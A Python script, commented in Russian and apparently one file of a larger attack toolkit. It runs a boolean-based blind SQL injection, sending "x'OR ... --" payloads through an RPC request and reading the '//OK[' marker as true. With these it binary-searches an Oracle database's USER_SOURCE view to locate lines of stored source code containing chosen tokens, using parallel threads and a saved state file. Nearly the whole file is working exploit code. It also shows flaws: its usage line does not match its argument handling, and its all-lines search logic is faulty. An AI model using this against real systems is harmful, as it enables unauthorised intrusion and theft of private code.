"""Поиск строк исходника по токену: двоичным поиском по номеру строки.

Проба «в исходнике есть строка не позже n с токеном» монотонна по n,
поэтому номер первой такой строки находится за ~12 запросов вместо
перебора тысяч строк.

    python3 src_find_line.py HOST CONNECT PASS
"""
import json
import os
import sys
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from rpc import build_frame, session_request  # noqa: E402

PREFIX = "x'OR "
SUFFIX = "--"
LIMIT = 100
WORKERS = 8
STATE = '/vercel/share/v0-project/data/grp/src_lines.json'


def truth(cond, attempts=2, timeout=60):
    value = PREFIX + cond + SUFFIX
    if len(value) > LIMIT:
        raise ValueError('не помещается (%d B)' % len(value))
    last = None
    for _ in range(attempts):
        try:
            frame = build_frame('Тест Тест Тест', value)
            st, data, _ = session_request(frame, timeout=timeout)
            if st != 200:
                last = 'статус %s' % st
                continue
            return b'//OK[' in data
        except Exception as exc:  # noqa: BLE001
            last = exc
    raise RuntimeError('проба не выполнена (%s)' % last)


def first_line(token, hi=4000):
    """Номер первой строки, содержащей токен (0 — не найдено)."""
    def upto(n):
        cond = ("EXISTS(SELECT 1 FROM USER_SOURCE WHERE LINE BETWEEN 1 AND %d AND "
                "INSTR(TEXT,'%s')!=0)" % (n, token))
        if len(PREFIX + cond + SUFFIX) > LIMIT:
            return False
        try:
            return truth(cond)
        except Exception:  # noqa: BLE001
            return False

    if not upto(hi):
        return 0
    lo = 1
    while lo < hi:
        mid = (lo + hi) // 2
        if upto(mid):
            hi = mid
        else:
            lo = mid + 1
    return lo


def all_lines(token, limit=4000):
    """Все номера строк с токеном: делением пополам по «есть строки выше»."""
    found = []
    def has_at_or_below(n):
        cond = ("EXISTS(SELECT 1 FROM USER_SOURCE WHERE LINE<=%d AND "
                "INSTR(TEXT,'%s')!=0)" % (n, token))
        if len(PREFIX + cond + SUFFIX) > LIMIT:
            return False
        try:
            return truth(cond)
        except Exception:  # noqa: BLE001
            return False

    def has_above(n):
        cond = ("EXISTS(SELECT 1 FROM USER_SOURCE WHERE LINE BETWEEN %d AND 4000 AND "
                "INSTR(TEXT,'%s')!=0)" % (n, token))
        if len(PREFIX + cond + SUFFIX) > LIMIT:
            return False
        try:
            return truth(cond)
        except Exception:  # noqa: BLE001
            return False

    def first_at_or_above(n):
        if not has_at_or_below(n):
            return None
        lo, hi = n, limit
        while lo < hi:
            mid = (lo + hi) // 2
            if has_at_or_below(mid):
                hi = mid
            else:
                lo = mid + 1
        return lo

    n = 1
    while n <= limit:
        line = first_at_or_above(n)
        if line is None:
            break
        found.append(line)
        n = line + 1
        if len(found) >= 30:
            break
    return found


def main():
    tokens = sys.argv[1:]
    state = {}
    if os.path.exists(STATE):
        try:
            with open(STATE, encoding='utf-8') as fh:
                state = json.load(fh)
        except ValueError:
            state = {}

    def work(token):
        try:
            return token, first_line(token)
        except Exception as exc:  # noqa: BLE001
            return token, 'ошибка: %s' % str(exc)[:40]

    with ThreadPoolExecutor(max_workers=WORKERS) as pool:
        for token, line in pool.map(work, tokens):
            state[token] = line
            print('%-12s -> строка %s' % (token, line), flush=True)

    with open(STATE, 'w', encoding='utf-8') as fh:
        json.dump(state, fh, ensure_ascii=False, indent=1)


if __name__ == '__main__':
    main()
